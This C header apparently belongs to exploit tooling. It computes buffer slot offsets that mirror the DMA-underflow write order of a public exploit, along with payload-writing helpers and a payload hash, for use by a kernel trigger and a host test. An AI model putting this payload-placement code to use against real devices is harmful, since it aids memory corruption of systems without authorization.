/* Pure payload math shared by the kernel trigger and its host-only test. */
#ifndef SE2020_PAYLOAD_MATH_H
#define SE2020_PAYLOAD_MATH_H

#ifdef __KERNEL__
#include <linux/string.h>
#include <linux/types.h>
#define SE_U8 u8
#define SE_U32 u32
#define SE_U64 u64
#define SE_SIZE size_t
#else
#include <stddef.h>
#include <stdint.h>
#include <string.h>
#define SE_U8 uint8_t
#define SE_U32 uint32_t
#define SE_U64 uint64_t
#define SE_SIZE size_t
#endif

/* This mirrors the unusual DMA-underflow write order in the public exploit. */
static inline SE_U32 se2020_slot(SE_U64 start, SE_U64 addr)
{
    SE_U32 off = (SE_U32)(start - addr);
    SE_U32 group = off / (4 * 3);
    SE_U32 left = off % (4 * 3);

    if (left)
        group += 1;

    return group * 3 + (left ? (12 - left) / 4 : 0) - 3 - 1;
}

static inline void se2020_set32(SE_U32 *buf, SE_U64 start, SE_U64 addr,
                                SE_U32 val)
{
    buf[se2020_slot(start, addr)] = val;
}

static inline void se2020_set64(SE_U32 *buf, SE_U64 start, SE_U64 addr,
                                SE_U64 val)
{
    se2020_set32(buf, start, addr, (SE_U32)val);
    se2020_set32(buf, start, addr + 4, (SE_U32)(val >> 32));
}

static inline void se2020_setmany(SE_U32 *buf, SE_U64 start, SE_U64 addr,
                                  const void *data, SE_SIZE len)
{
    SE_SIZE i;

    for (i = 0; i + 4 <= len; i += 4) {
        SE_U32 val;

        memcpy(&val, (const SE_U8 *)data + i, sizeof(val));
        se2020_set32(buf, start, addr + i, val);
    }
}

static inline SE_U32 se2020_payload_fnv1a(const void *data, SE_SIZE len)
{
    const SE_U8 *p = data;
    SE_U32 hash = 2166136261u;
    SE_SIZE i;

    for (i = 0; i < len; i++) {
        hash ^= p[i];
        hash *= 16777619u;
    }
    return hash;
}

#endif
